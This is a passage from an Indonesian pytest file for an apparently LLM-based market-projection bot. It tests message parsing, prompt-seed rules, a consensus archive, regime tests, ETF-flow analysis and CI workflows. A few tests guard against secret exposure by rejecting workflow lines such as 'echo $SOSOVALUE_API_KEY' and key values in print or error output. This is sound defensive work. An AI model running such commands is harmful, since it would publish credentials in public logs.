    ("prediksi cpi nanti bullish for gold?", None),
])
def test_target_dari_pesan(pesan, harap):
    """Target user harus terbaca UTUH supaya bisa diuji proyeksi.py --target.

    '4.000' adalah empat ribu, bukan empat koma nol; '55k' lima puluh lima ribu; dan
    '0,002551' desimal. Salah membaca berarti menguji angka yang berbeda dari yang ditanya.
    """
    assert bot.target_dari_pesan(pesan) == harap


@pytest.mark.parametrize("pesan,hari", [
    ("emas target 4.000 tahun ini", 250),
    ("btc bisa ke 55k dalam sebulan?", 30),
    ("prospek eth minggu ini", 10),
    ("sol gimana hari ini", 5),
    ("solana berpotensi naik sampai $200?", 60),
])
def test_horizon_dari_pesan(pesan, hari):
    """Target tanpa horizon tidak bisa salah — horizon wajib ikut kata waktunya."""
    assert bot.horizon_dari_pesan(pesan) == hari


@pytest.mark.parametrize("pesan,simbol", [
    ("solana berpotensi naik sampai $200?", "SOL"),
    ("analisa solana", "SOL"),
    ("bitcoin gimana", "BTC"),
    ("ethereum prospeknya", "ETH"),
])
def test_nama_koin_panjang_dikenali(pesan, simbol):
    """Nama panjang sempat tak dikenali sama sekali walau tickernya ada di daftar.

    Akibatnya berantai: aset None -> bukan pertanyaan pasar -> tanpa aturan kalibrasi
    DAN tanpa brief. Orang justru menulis nama panjang saat tidak memakai perintah.
    """
    assert bot.aset_dari_pesan(pesan) == ("crypto", simbol)


def test_nama_koin_tidak_salah_tangkap():
    """Batas kata harus dijaga: 'solanaverse' bukan Solana."""
    assert bot.aset_dari_pesan("solanaverse gimana") == (None, None)


@pytest.mark.parametrize("pesan,ada", [
    ("solana berpotensi naik sampai $200?", True),
    ("prediksi cpi nanti bullish for gold?", True),
    ("target eth di mana", True),
    ("harga btc berapa sekarang", False),
    ("halo", False),
])
def test_seed_forecaster_dimuat_saat_diminta_proyeksi(pesan, ada):
    """Seed FORECASTER berat; ikut hanya kalau memang diminta proyeksi."""
    p = bot.build_chat_prompt(pesan, "", None)
    assert ("FORECASTER — proyeksi" in p) is ada


def test_analisa_selalu_membawa_forecaster():
    """Analisa penuh berujung pada target & skenario, jadi seed-nya selalu ikut."""
    for sektor in ("crypto", "forex", "saham"):
        teks = bot.rakit_peran(sektor)
        assert "FORECASTER — proyeksi" in teks, sektor
        assert "## Proyeksi" in teks, f"blok sektor {sektor} tidak terpasang"


def test_larangan_prediksi_lama_sudah_dicabut():
    """Kontradiksi prompt menghasilkan perilaku tidak konsisten.

    inti.md dulu melarang memprediksi harga secara total, sementara seed FORECASTER
    memerintahkan sebaliknya. Yang berlaku sekarang: angka BOLEH, asal tidak telanjang.
    """
    teks = open(os.path.join(AKAR, "cloud", "prompts", "peran", "inti.md"),
                encoding="utf-8").read()
    assert "Tugasmu BUKAN memprediksi harga" not in teks
    assert "memPROYEKSIkannya secara terukur" in teks


def test_syarat_proyeksi_lengkap_di_seed():
    """Lima syarat itulah yang memisahkan proyeksi dari ramalan — jangan sampai terkikis."""
    teks = open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                encoding="utf-8").read()
    for wajib in ("Metode", "Horizon", "Rentang, bukan titik", "Pembatal", "Basis kejadian"):
        assert wajib in teks, f"syarat '{wajib}' hilang"
    for sektor in ("prediktor-crypto", "prediktor-forex", "prediktor-saham"):
        assert sektor in teks, f"blok {sektor} hilang"
    # Batas yang paling mudah dilupakan saat prompt dirapikan.
    assert "TIDAK ADA EDGE ARAH" in teks
    assert "bukan konsensus ekonom Wall Street" in teks


def test_batas_nfp_fomc_dinyatakan_di_seed():
    """NFP/PPI/FOMC TIDAK punya konsensus historis di sumber gratis mana pun.

    Tanpa aturan eksplisit, model akan memperlakukan "perubahan terhadap bulan lalu"
    sebagai kejutan terhadap ekspektasi — padahal NFP -23 ribu bisa disambut naik kalau
    konsensus memperkirakan lebih buruk. Batas ini harus tetap tertulis.
    """
    # Spasi dinormalkan: prompt dibungkus pada 96 kolom, jadi kalimatnya sering terpotong
    # baris. Tes yang peka pembungkusan akan gagal setiap kali paragrafnya dirapikan.
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    # Golongan "tanpa ukuran kejutan" kini KOSONG: FOMC dapat seri Bauer-Swanson, NFP dan
    # PPI dapat konsensus SoSoValue sejak 2010. Yang tersisa dari batas lama hanya jebakan
    # membaca perubahan bulanan sebagai kejutan.
    assert "BUKAN kejutan terhadap ekspektasi" in teks
    assert "PPI: tidak ada temuan" in teks, "hasil nol PPI harus tercatat"
    assert "TIDAK punya jejak vintage" in teks, "batas konsensus SoSoValue hilang"


def _berkas_disimpan_workflow():
    """Berkas yang disimpan langkah "Simpan ingatan terverifikasi" di bot.yml.

    Daftarnya ditulis SEKALI di BERKAS, lalu dipakai pemeriksaan status maupun git add
    lewat $ADA (hanya berkas yang benar-benar ada). Dulu daftar itu ditulis dua kali dan
    tes-tes di bawah menghitung kemunculan teksnya — tapi hitungan itu justru yang
    memastikan masukan.jsonl ada di git add, penyebab crash penyimpanan 8-16 Sep 2026.
    Pemeriksaan ini struktural: berkasnya terdaftar, dan daftarnya dipakai keduanya.
    """
    import re
    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                encoding="utf-8").read()
    m = re.search(r'BERKAS="([^"]+)"', alur)
    assert m, "daftar BERKAS di langkah simpan ingatan hilang"
    assert "git status --porcelain $ADA" in alur and "git add $ADA" in alur,         "BERKAS harus dipakai pemeriksaan status DAN git add"
    return set(m.group(1).split())


def test_cache_baru_ikut_disimpan_workflow():
    """Runner ephemeral: cache yang tidak di-commit balik berarti ditarik ulang tiap run.

    Untuk jadwal.py itu bukan sekadar boros — BLS tanpa kunci dibatasi 25 permintaan
    per hari, jadi cache yang tidak bertahan bisa menghabiskan kuotanya.
    """
    disimpan = _berkas_disimpan_workflow()
    for berkas in ("cloud/data/kejutan_cache.json", "cloud/data/jadwal_cache.json"):
        assert berkas in disimpan, f"{berkas} harus ikut disimpan"


# ------------------------------------------------- arsip konsensus Forex Factory
import arsip  # noqa: E402


def _arsip_sementara(tmp_path, monkeypatch):
    monkeypatch.setattr(arsip, "ARSIP_PATH", str(tmp_path / "a.jsonl"))


def _acara(aktual, nama="Non-Farm Employment Change"):
    return [{"nama": nama, "mata_uang": "USD", "waktu": "2026-09-04T08:30:00-04:00",
             "dampak": "tinggi", "konsensus": "75K", "sebelumnya": "-23K", "aktual": aktual}]


def test_arsip_tidak_menghapus_aktual_dengan_cache_lama(tmp_path, monkeypatch):
    """Kegagalan paling merusak di arsip ini: aktual tertimpa kosong.

    Feed dibaca dari cache 6 jam, jadi satu acara bisa dibaca ulang dalam keadaan
    'belum rilis' SETELAH aktualnya sempat terekam. Arsip ini tidak punya cadangan di
    mana pun — Forex Factory membuang pekan yang sudah lewat — jadi menimpanya dengan
    kosong berarti angka itu hilang selamanya.
    """
    _arsip_sementara(tmp_path, monkeypatch)
    assert arsip.catat(_acara(None))[0] == 1
    assert arsip.catat(_acara("120K"))[1] == 1
    arsip.catat(_acara(None))
    tersimpan = list(arsip.muat().values())[0]
    assert tersimpan["aktual"] == "120K"


def test_arsip_tidak_menggandakan_acara_yang_sama(tmp_path, monkeypatch):
    """Upsert, bukan append: satu acara dibaca berkali-kali sepanjang pekan."""
    _arsip_sementara(tmp_path, monkeypatch)
    for _ in range(4):
        arsip.catat(_acara("120K"))
    assert len(arsip.muat()) == 1


def test_arsip_hanya_dampak_tinggi(tmp_path, monkeypatch):
    """Dampak rendah lima kali lebih banyak dan tak pernah dipakai untuk studi kejutan."""
    _arsip_sementara(tmp_path, monkeypatch)
    rendah = _acara("120K")
    rendah[0]["dampak"] = "rendah"
    assert arsip.catat(rendah) == (0, 0, 0)


@pytest.mark.parametrize("aktual,konsensus,harap", [
    ("0.4%", "0.2%", 0.2),
    ("-23K", "75K", -98.0),
    ("2.50T", "3.06T", -0.56),
    ("0.2%", "150K", None),      # satuan beda -> tidak berarti
    (None, "75K", None),
    ("120K", None, None),
])
def test_arsip_kejutan_hanya_bila_satuan_sama(aktual, konsensus, harap):
    """aktual - konsensus hanya sah kalau satuannya sama; '0.2%' - '150K' itu omong kosong."""
    hasil = arsip.kejutan({"aktual": aktual, "konsensus": konsensus})
    if harap is None:
        assert hasil is None
    else:
        assert hasil == pytest.approx(harap)


def test_arsip_status_menandai_sampel_kecil(tmp_path, monkeypatch):
    """Arsip tumbuh dari nol — selama tipis, ia harus MENOLAK dianggap bukti."""
    _arsip_sementara(tmp_path, monkeypatch)
    arsip.catat(_acara("120K"))
    st = arsip.status()
    assert st["siap_dipakai"] == "BELUM ADA"
    assert "tidak" in st["aturan_pakai"].lower()


def test_arsip_dilindungi_workflow():
    """Hanya-tambah: ikut di-commit balik, dan dijaga agar tidak menyusut."""
    assert "cloud/data/arsip_konsensus.jsonl" in _berkas_disimpan_workflow()
    tes_yml = open(os.path.join(AKAR, ".github", "workflows", "tes.yml"),
                   encoding="utf-8").read()
    assert "arsip_konsensus.jsonl" in tes_yml and "menyusut" in tes_yml


import kejutan as _kejutan  # noqa: E402


def _catatan(tanggal, kejutan_pp, ret_h1, aktual=0.2):
    return {"tanggal": tanggal, "kejutan_pp": kejutan_pp, "aktual": aktual,
            "ret": {0: 0.0, 1: ret_h1, 5: ret_h1}}


def test_vonis_rezim_menandai_tanda_yang_berbalik(monkeypatch):
    """Temuan yang tandanya berbalik antar potongan TIDAK boleh dipakai meramal.

    Ini yang terjadi pada emas: selisih H+5 gabungan -0,30% ternyata artefak periode
    2022-2026 (+0,25 / +0,19 / -2,06 saat dipotong kronologis).
    """
    # Paruh awal: panas lebih BAIK. Paruh akhir: panas lebih BURUK. Tanda pasti berbalik.
    catatan = []
    for i in range(30):
        catatan.append(_catatan(f"2014-{i % 12 + 1:02d}-10", 0.1, 1.0))
        catatan.append(_catatan(f"2015-{i % 12 + 1:02d}-10", -0.1, 0.0))
    for i in range(30):
        catatan.append(_catatan(f"2024-{i % 12 + 1:02d}-10", 0.1, -1.0))
        catatan.append(_catatan(f"2025-{i % 12 + 1:02d}-10", -0.1, 0.0))
    hasil = _kejutan.reaksi_per_rezim("X", [], False, catatan=catatan,
                                      meta={"simbol": "X", "jendela_harga": "-"})
    assert hasil["vonis_H+1"]["tanda_bertahan"] is False
    assert "artefak" in hasil["vonis_H+1"]["tindakan"]


def test_vonis_rezim_mengakui_tanda_yang_bertahan():
    """Kalau tandanya sama di semua potongan, vonisnya harus mengakui — bukan menolak buta."""
    catatan = []
    for tahun in (2014, 2018, 2024):
        for i in range(20):
            catatan.append(_catatan(f"{tahun}-{i % 12 + 1:02d}-10", 0.1, -0.5))
            catatan.append(_catatan(f"{tahun}-{i % 12 + 1:02d}-11", -0.1, 0.0))
    hasil = _kejutan.reaksi_per_rezim("X", [], False, catatan=catatan,
                                      meta={"simbol": "X", "jendela_harga": "-"})
    assert hasil["vonis_H+1"]["tanda_bertahan"] is True


def test_uji_rezim_menolak_sampel_terlalu_tipis():
    """Memotong 20 rilis jadi tujuh bagian menghasilkan angka yang terlihat sah tapi kosong."""
    catatan = [_catatan(f"2024-{i % 12 + 1:02d}-10", 0.1, 0.5) for i in range(20)]
    hasil = _kejutan.reaksi_per_rezim("X", [], False, catatan=catatan,
                                      meta={"simbol": "X", "jendela_harga": "-"})
    assert "tidak_tersedia" in hasil


def test_seed_menegakkan_hasil_uji_rezim():
    """Temuan H+5 yang gugur harus tertulis, bukan hanya diketahui saat pengujian."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "uji_ketahanan_per_rezim` LEBIH DULU" in teks
    assert "tanda_bertahan: false" in teks
    assert "TIDAK ADA EDGE ARAH" in teks


def test_brief_forex_membawa_uji_rezim():
    """Produksi harus melihat uji ketahanannya, bukan cuma angka gabungan."""
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "--rezim" in sumber, "flag --rezim tidak dipakai di pengumpulan data"
    assert sumber.count("--rezim") >= 2, "jalur analisa DAN jalur proyeksi harus memakainya"


def test_fomc_tidak_lagi_digolongkan_tanpa_ukuran_kejutan():
    """Seed sempat menyatakan dua hal berlawanan tentang FOMC sekaligus.

    Bagian NFP/PPI dulu menulis 'tidak ada konsensus historis untuk ketiga acara ini',
    sementara bagian berikutnya menjelaskan seri kejutan FOMC dari SF Fed. Prompt yang
    berkontradiksi menghasilkan perilaku acak.
    """
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "historis untuk ketiga acara ini" not in teks
    assert "konsensus historis untuk NFP dan PPI" not in teks, (
        "klaim itu sudah tidak benar — riwayat SoSoValue memuat konsensus sejak 2010")
    assert "Bauer-Swanson" in teks


def test_seed_fomc_menolak_dipakai_sebagai_ramalan():
    """Kejutan FOMC diukur SETELAH pengumuman — memakainya untuk meramal itu salah kaprah."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "BUKAN ramalan" in teks
    assert "berakhir 13 Desember 2023" in teks
    assert "H+5 TIDAK bertahan" in teks


def test_kejutan_fomc_memakai_label_sisi_yang_benar():
    """Pada FOMC, positif berarti HAWKISH — bukan 'inflasi lebih panas'."""
    assert _kejutan.LABEL_SISI["fomc"] == ("kejutan_hawkish", "kejutan_dovish")
    catatan = [{"tanggal": f"202{i//9}-0{i%9+1}-10", "kejutan_pp": 1.0 if i % 2 else -1.0,
                "aktual": None, "ret": {0: 0.0, 1: -0.5 if i % 2 else 0.5, 5: 0.0}}
               for i in range(20)]
    hasil = _kejutan.reaksi_harga("X", [], False, catatan=catatan,
                                  meta={"simbol": "X", "jendela_harga": "-"}, sisi="fomc")
    assert "kejutan_hawkish" in hasil and "kejutan_lebih_panas" not in hasil


def test_potongan_tipis_ditandai():
    """Vonis yang bersandar pada sisi 8 kejadian harus terlihat tipisnya."""
    catatan = [{"tanggal": f"2020-{i % 12 + 1:02d}-10",
                "kejutan_pp": 1.0 if i < 40 else -1.0, "aktual": None,
                "ret": {0: 0.0, 1: -0.5 if i < 40 else 0.5, 5: 0.0}} for i in range(48)]
    hasil = _kejutan.reaksi_per_rezim("X", [], False, catatan=catatan,
                                      meta={"simbol": "X", "jendela_harga": "-"})
    assert hasil.get("potongan_bersampel_tipis"), "potongan bersampel tipis tidak ditandai"


def test_peringatan_cakupan_saat_irisan_pendek():
    """Riwayat harga pendek menghasilkan angka yang tetap terlihat rapi — itu bahayanya."""
    kecil = [{"tanggal": f"2026-{i + 1:02d}-10", "kejutan_pp": 0.1 if i % 2 else -0.1,
              "aktual": 0.2, "ret": {0: 0.0, 1: 0.3, 5: 0.5}} for i in range(10)]
    h = _kejutan.reaksi_harga("BTC", [], False, catatan=kecil,
                              meta={"simbol": "BTC", "jendela_harga": "-"})
    assert "peringatan_cakupan" in h

    besar = [{"tanggal": f"202{i // 12}-{i % 12 + 1:02d}-10",
              "kejutan_pp": 0.1 if i % 2 else -0.1, "aktual": 0.2,
              "ret": {0: 0.0, 1: 0.3, 5: 0.5}} for i in range(40)]
    h2 = _kejutan.reaksi_harga("SPX", [], False, catatan=besar,
                               meta={"simbol": "SPX", "jendela_harga": "-"})
    assert "peringatan_cakupan" not in h2


def test_studi_rilis_tidak_dipasang_ke_jalur_crypto():
    """Seri FOMC berakhir 2023-12; candle crypto gratis mulai jauh sesudahnya.

    Irisannya bukan sedikit melainkan praktis nol, jadi memasangnya di jalur crypto hanya
    menghasilkan bagian kosong yang memakan token — dan lebih buruk, mengundang model
    meminjam angka dari emas.
    """
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    awal = sumber.index("def data_mentah_crypto")
    blok = sumber[awal:sumber.index("def data_mentah_pasar")]
    assert '"--indikator", "CPI"' not in blok, (
        "studi CPI dibuang dari crypto: irisannya belasan kejadian, peringatan_cakupan "
        "selalu menyala, dan 5 rb karakter dibayar untuk kesimpulan 'tidak bisa dibaca'")
    assert '"FOMC"' not in blok, "FOMC tidak boleh dipasang di jalur crypto"


def test_saham_hanya_membawa_cpi():
    """FOMC dan NFP dibuang dari jalur saham demi muatan.

    Prompt sintesis saham mencapai ~27.700 token; untuk saham individual tanggal earnings
    hampir selalu mengalahkan kejutan makro, jadi dua studi tambahan itu pertukaran buruk.
    Jalur FOREX tetap membawa ketiganya karena di sana makro justru penggeraknya.
    """
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = sumber[sumber.index("def data_mentah_pasar"):]
    blok = blok[:blok.index("ThreadPoolExecutor")]
    saham = blok[blok.index('if jenis == "saham":'):blok.index("    else:")]
    assert '"CPI"' in saham
    assert '"FOMC"' not in saham, "FOMC seharusnya sudah dibuang dari jalur saham"
    assert '"NFP"' not in saham, "NFP seharusnya sudah dibuang dari jalur saham"
    # Forex TIDAK ikut dipangkas.
    forex = blok[blok.index("    else:"):]
    for ind in ('"FOMC"', '"NFP"', '"CPI"'):
        assert ind in forex, f"{ind} hilang dari jalur forex"


def test_seed_melarang_meminjam_angka_makro_untuk_saham():
    """Tidak diukur BUKAN berarti boleh dikarang atau dipinjam dari emas."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "SENGAJA TIDAK ada di brief saham" in teks
    assert "jangan meminjam angka emas" in teks


def test_seed_menolak_meminjam_angka_fomc_untuk_crypto():
    """Larangannya tetap, kalimatnya berubah saat studi CPI dibuang dari jalur crypto.

    Dulu seed menyuruh memeriksa `peringatan_cakupan` lebih dulu; bagian itu kini tidak
    dijalankan sama sekali untuk crypto, jadi yang tersisa adalah larangan meminjam.
    """
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "meminjam angka dari emas atau saham" in teks
    assert "tidak diukur" in teks


# ------------------------------------------------------------ adapter SoSoValue
import sosovalue  # noqa: E402


def test_sosovalue_tanpa_kunci_tidak_mati(capsys, monkeypatch):
    """Pola yang sama dengan Finnhub: melaporkan tidak tersedia, bukan menggagalkan analisa."""
    monkeypatch.delenv("SOSOVALUE_API_KEY", raising=False)
    data, dari_cache, err = sosovalue.panggil("/openapi/v1/apa/pun")
    assert data is None and err and "SOSOVALUE_API_KEY" in err


def test_sosovalue_kunci_tidak_pernah_masuk_keluaran():
    """Repo ini PUBLIK dan log Actions ikut terbaca publik.

    Kunci hanya boleh muncul sebagai header permintaan. Satu f-string ceroboh yang
    memasukkannya ke pesan galat akan menerbitkannya selamanya.
    """
    sumber = open(os.path.join(AKAR, "cloud", "sosovalue.py"), encoding="utf-8").read()
    # Nilai kunci hanya boleh dipakai di satu tempat: header x-soso-api-key.
    assert sumber.count('h["x-soso-api-key"] = key') == 1
    for baris in sumber.splitlines():
        telanjang = baris.strip()
        if telanjang.startswith("#") or '"""' in telanjang:
            continue
        if ("print(" in telanjang or "pesan +=" in telanjang or "return None, False" in telanjang):
            assert "key" not in telanjang.replace("SOSOVALUE_API_KEY", ""), telanjang


def test_workflow_periksa_tidak_menggemakan_kunci():
    alur = open(os.path.join(AKAR, ".github", "workflows", "periksa-sosovalue.yml"),
                encoding="utf-8").read()
    assert "workflow_dispatch" in alur, "harus manual, bukan terjadwal"
    assert "echo $SOSOVALUE_API_KEY" not in alur
    assert 'echo "$SOSOVALUE_API_KEY"' not in alur


def test_sosovalue_semua_akses_lewat_satu_pintu():
    """Tier gratisnya berstatus Demo dan bisa jadi berbayar. Kalau aksesnya tersebar,
    mencabutnya berarti membongkar pipeline."""
    sumber = open(os.path.join(AKAR, "cloud", "sosovalue.py"), encoding="utf-8").read()
    assert sumber.count("urlopen") == 1, "hanya boleh ada satu tempat memanggil jaringan"
    for lain in ("bot_oneshot.py", "kejutan.py", "jadwal.py", "arsip.py"):
        teks = open(os.path.join(AKAR, "cloud", lain), encoding="utf-8").read()
        assert "openapi.sosovalue.com" not in teks, f"{lain} memanggil SoSoValue langsung"


def test_temuan_nfp_tercatat_dengan_horizonnya():
    """Efek NFP nyata TAPI hanya pada hari rilis — dua-duanya harus tertulis.

    Kalau cuma 'ada efek' yang dicatat, model akan memakainya untuk target beberapa hari;
    kalau cuma 'tidak bertahan', temuannya hilang sama sekali.
    """
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "hanya pada HARI RILIS" in teks
    assert "H+1 dan H+5: gugur" in teks
    assert "tidak bertahan sampai besok" in teks


def test_vonis_menyertakan_hari_rilis():
    """Mengecualikan H dari vonis sempat menyembunyikan satu-satunya sinyal NFP."""
    catatan = []
    for tahun in (2014, 2018, 2024):
        for i in range(20):
            # Kejutan positif -> turun PADA HARI ITU, lalu acak sesudahnya.
            catatan.append({"tanggal": f"{tahun}-{i % 12 + 1:02d}-10", "kejutan_pp": 1.0,
                            "aktual": None, "ret": {0: -0.8, 1: 0.2 if i % 2 else -0.2, 5: 0.0}})
            catatan.append({"tanggal": f"{tahun}-{i % 12 + 1:02d}-11", "kejutan_pp": -1.0,
                            "aktual": None, "ret": {0: 0.1, 1: -0.2 if i % 2 else 0.2, 5: 0.0}})
    hasil = _kejutan.reaksi_per_rezim("X", [], False, catatan=catatan,
                                      meta={"simbol": "X", "jendela_harga": "-"})
    assert "vonis_H" in hasil, "hari rilis harus ikut divonis"
    assert hasil["vonis_H"]["tanda_bertahan"] is True


# ------------------------------------------------------------------ arus ETF spot
import etf as _etf  # noqa: E402


def _muat_etf_tersimpan(jenis):
    """Data ETF asli yang ditarik CI — dipakai supaya tes menguji angka nyata, bukan karangan."""
    berkas = os.path.join(AKAR, "cloud", "data", "sosovalue_etf.json")
    with open(berkas, encoding="utf-8") as f:
        simpan = json.load(f)
    isi = simpan["data"].get(f"{jenis}/historis")
    baris = isi.get("data") if isinstance(isi, dict) else isi
    baris = [b for b in baris if isinstance(b, dict) and b.get("date")]
    baris.sort(key=lambda b: b["date"])
    return baris, None


def test_etf_hanya_btc_dan_eth():
    """Koin lain TIDAK punya ETF spot AS. Meminjam angka BTC untuk SOL itu karangan."""
    h = _etf.analisa("SOL")
    assert "tidak_tersedia" in h
    assert "JANGAN" in h["tidak_tersedia"]


def test_etf_menghitung_dari_data_nyata(monkeypatch):
    """Diuji terhadap balasan API yang sebenarnya, bukan data buatan."""
    import sosovalue
    monkeypatch.setattr(sosovalue, "historis_etf", _muat_etf_tersimpan)
    h = _etf.analisa("BTC")
    assert h["hari_terekam"] == 300
    assert h["arus_5_hari"]["persentil"] is not None
    assert 0 <= h["arus_5_hari"]["persentil"] <= 100
    # Umur data ETF selalu beberapa hari; peringatannya harus menyala.
    # Peringatan kesegaran hanya menyala di atas 3 hari, jadi tes TIDAK boleh menuntutnya
    # selalu ada — data yang baru disegarkan justru membuatnya diam. Yang diuji: ambangnya.
    assert h["umur_data_hari"] >= 0
    assert ("peringatan_kesegaran" in h) == (h["umur_data_hari"] >= 3)


def test_etf_menandai_divergensi_harga_vs_arus(monkeypatch):
    """Bagian paling bernilai: harga dan arus berpisah.

    Ini yang tidak terlihat dari chart maupun on-chain, dan justru sinyal yang dicari
    kerangka kesehatan pasar.
    """
    import sosovalue
    baris = [{"date": f"2026-0{i // 28 + 1}-{i % 28 + 1:02d}",
              "totalNetInflow": -50_000_000.0, "totalNetAssets": 1e10,
              "cumNetInflow": 1e9} for i in range(60)]
    monkeypatch.setattr(sosovalue, "historis_etf", lambda j="us-btc-spot": (baris, None))
    monkeypatch.setattr(_etf, "_gerak_harga", lambda s, n: 8.0)   # harga NAIK
    h = _etf.analisa("BTC")
    assert "distribusi" in h["divergensi_20_hari"]["pola"].lower()

    monkeypatch.setattr(_etf, "_gerak_harga", lambda s, n: -8.0)  # harga TURUN
    for b in baris:
        b["totalNetInflow"] = 50_000_000.0
    h2 = _etf.analisa("BTC")
    assert "akumulasi" in h2["divergensi_20_hari"]["pola"].lower()


def test_etf_tanpa_kunci_tidak_mati(monkeypatch):
    """Pola yang sama dengan Finnhub: lapor tidak tersedia, analisa crypto tetap jalan."""
    monkeypatch.delenv("SOSOVALUE_API_KEY", raising=False)
    import sosovalue
    monkeypatch.setattr(sosovalue, "_muat_cache", dict)
    h = _etf.analisa("BTC")
    assert "tidak_tersedia" in h


def test_etf_hanya_dijalankan_untuk_btc_eth():
    """Koin lain akan menolak dengan pesan yang sama tiap kali — jangan buang waktu."""
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = sumber[sumber.index("def data_mentah_crypto"):sumber.index("def data_mentah_pasar")]
    assert 'if t in ("BTC", "ETH"):' in blok
    assert "cloud/etf.py" in blok


def test_kunci_sosovalue_dioper_ke_runner():
    """Arus ETF berubah tiap hari, jadi harus ditarik saat analisa — bukan berkas tersimpan."""
    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    assert "SOSOVALUE_API_KEY: ${{ secrets.SOSOVALUE_API_KEY }}" in alur


def test_satu_sumber_kejutan_per_acara():
    """Menjalankan dua sumber untuk acara yang sama itu membayar dua kali.

    CPI kini memakai konsensus pasar SoSoValue di ketiga jalur; nowcast Cleveland Fed
    tetap ada sebagai cadangan lewat --sumber nowcast, tapi tidak ikut di brief.
    """
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert sumber.count('"--indikator", "CPI"') == 2, "CPI hanya di forex & saham"
    # Setiap pemanggilan CPI harus menyertakan sumber sosovalue.
    for potong in sumber.split('"--indikator", "CPI"')[1:]:
        assert '"sosovalue"' in potong[:120], "ada jalur CPI yang belum pakai konsensus pasar"


def test_kalender_tidak_lagi_di_brief_tapi_tetap_dijadwalkan():
    """Konsensusnya sudah dari SoSoValue, tapi arsip independen harus tetap tumbuh."""
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert '"cloud/kalender.py", "--ringkas"' not in sumber, "kalender.py masih di brief"
    rapor = open(os.path.join(AKAR, ".github", "workflows", "rapor.yml"),
                 encoding="utf-8").read()
    assert "cloud/kalender.py" in rapor, "arsip konsensus tidak akan tumbuh lagi"
    assert "cloud/data/arsip_konsensus.jsonl" in rapor


def test_perbedaan_antar_sumber_cpi_tercatat():
    """Dua definisi kejutan memberi tanda BERLAWANAN — itu temuan, bukan detail teknis."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "BERBALIK tergantung ekspektasi siapa" in teks
    assert "TIDAK punya edge arah untuk emas" in teks


def test_penyegaran_sosovalue_terjadwal_mingguan():
    """Riwayat konsensus disimpan sebagai berkas, jadi ia HANYA segar kalau ditarik ulang.

    Tanpa jadwal, rilis NFP/CPI/PPI baru tidak akan pernah masuk dan studi kejutan
    diam-diam memakai data yang makin tua tanpa tanda apa pun.
    """
    alur = open(os.path.join(AKAR, ".github", "workflows", "periksa-sosovalue.yml"),
                encoding="utf-8").read()
    assert 'cron: "0 5 * * 0"' in alur, "Minggu 05:00 UTC = 12:00 WIB"
    assert "workflow_dispatch" in alur, "harus tetap bisa dijalankan manual"
    assert "--tarik-riwayat" in alur and "--tarik-etf" in alur
    # Penemuan endpoint sudah selesai; menjalankannya mingguan membuang kuota.
    assert "--periksa --tarik" not in alur


def test_penyegaran_menyimpan_kedua_berkas():
    """Menarik tanpa menyimpan berarti runner ephemeral membuangnya begitu selesai."""
    alur = open(os.path.join(AKAR, ".github", "workflows", "periksa-sosovalue.yml"),
                encoding="utf-8").read()
    for berkas in ("cloud/data/sosovalue_riwayat.json", "cloud/data/sosovalue_etf.json"):
        assert alur.count(berkas) == 2, f"{berkas} harus ada di pemeriksaan DAN git add"


# Field yang dibuang --ringkas TAPI memuat kalimat imperatif. Boleh ada HANYA kalau aturannya
# sudah ditulis di seed, sehingga model tetap menerimanya. Daftar ini adalah ratchet: setiap
# tambahan baru menggagalkan tes sampai diputuskan secara sadar.
_IMPERATIF_DIIZINKAN = {
    ("proyeksi.py", "cara_pakai"),    # urutan level -> sudah ada di "Batas yang WAJIB disebut"
    ("sosovalue.py", "cara_pakai"),   # batas vintage -> sudah ada di blok forex
}


def test_aturan_keras_tidak_hilang_saat_ringkas():
    """--ringkas dipakai PRODUKSI, jadi apa pun yang dibuangnya tidak pernah sampai ke model.

    Bug nyata: aturan "angka gabungan TIDAK BOLEH dikutip sendirian" ditaruh di field
    bernama `cara_baca`, dan kalimat yang memberitahu model harus berbuat apa saat vonis
    gugur ditaruh di `arti`. Keduanya ada di _PANDUAN_STATIS, jadi produksi hanya menerima
    angka dan boolean telanjang.
    """
    from backtest import _PANDUAN_STATIS
    imperatif = ("TIDAK BOLEH", "WAJIB", "JANGAN", "Jangan", "jangan", "harus")
    temuan = []
    for berkas in ("kejutan.py", "proyeksi.py", "jadwal.py", "etf.py", "arsip.py",
                   "sosovalue.py", "indicators.py", "backtest.py", "makro.py", "kalender.py"):
        teks = open(os.path.join(AKAR, "cloud", berkas), encoding="utf-8").read()
        for nama in _PANDUAN_STATIS:
            for m in re.finditer('"' + nama + r'":\s*\(?((?:\s*"[^"]*")+)', teks):
                if any(k in m.group(1) for k in imperatif):
                    if (berkas, nama) not in _IMPERATIF_DIIZINKAN:
                        temuan.append(f"{berkas}:{nama}")
    assert not temuan, ("aturan keras berada di field yang dibuang --ringkas: "
                        + ", ".join(sorted(set(temuan))))


def test_field_mutu_bukan_nama_yang_dibuang():
    """Nama-nama ini sengaja dipilih supaya lolos dari _PANDUAN_STATIS."""
